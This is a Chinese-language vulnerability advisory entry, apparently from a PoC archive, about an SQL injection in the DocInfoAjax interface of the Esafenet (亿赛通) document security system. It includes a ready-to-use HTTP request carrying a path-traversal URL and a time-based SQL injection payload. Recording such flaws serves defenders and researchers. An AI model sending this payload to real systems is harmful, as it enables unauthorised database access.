---
title: 亿赛通电子文档安全管理系统 DocInfoAjax SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 亿赛通电子文档安全管理系统
published: '2024-04-29'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/87f1ab3b-d500-411e-adcd-f4fdaa7a4a82
biupoc_url: https://poc.biu.life/ti/-7RGIjuvD85VdHrl9D9vtxgLKuPAywFpCEmwryX6zL95zR-oI1TNTYIxTaNirp_uiq7mYGrRodq_RD0RhinhnPdU0DFXhD1hM8aH7fIlAYXVfXap61mdjpo-c7kSmg
references:
- https://www.ddpoc.com/DVB-2024-6966.html
---

# 亿赛通电子文档安全管理系统 DocInfoAjax SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-7RGIjuvD85VdHrl9D9vtxgLKuPAywFpCEmwryX6zL95zR-oI1TNTYIxTaNirp_uiq7mYGrRodq_RD0RhinhnPdU0DFXhD1hM8aH7fIlAYXVfXap61mdjpo-c7kSmg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：亿赛通电子文档安全管理系统
- **收录日期**：2024-04-29
- **PoC 状态**：Public

## 描述

由于亿赛通电子文档安全管理系统 DocInfoAjax接口的id参数处对传入的数据没有预编译和充足的校验，导致该接口存在SQL注入漏洞，未授权的攻击者可获取数据库敏感信息。

## PoC

```http
POST /CDGServer3/js/../DocInfoAjax HTTP/1.1
Host: your-ip
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.3538.77 Safari/537.36
Content-Type: application/x-www-form-urlencoded

command=JudgeHasFile&logicpath==-1'waitfor delay '0:0:5'--
```

独立文件：[`pocs/2024/2024_亿赛通电子文档安全管理系统-docinfoajax-sql注入漏洞.http`](../../pocs/2024/2024_亿赛通电子文档安全管理系统-docinfoajax-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/87f1ab3b-d500-411e-adcd-f4fdaa7a4a82
- https://www.ddpoc.com/DVB-2024-6966.html
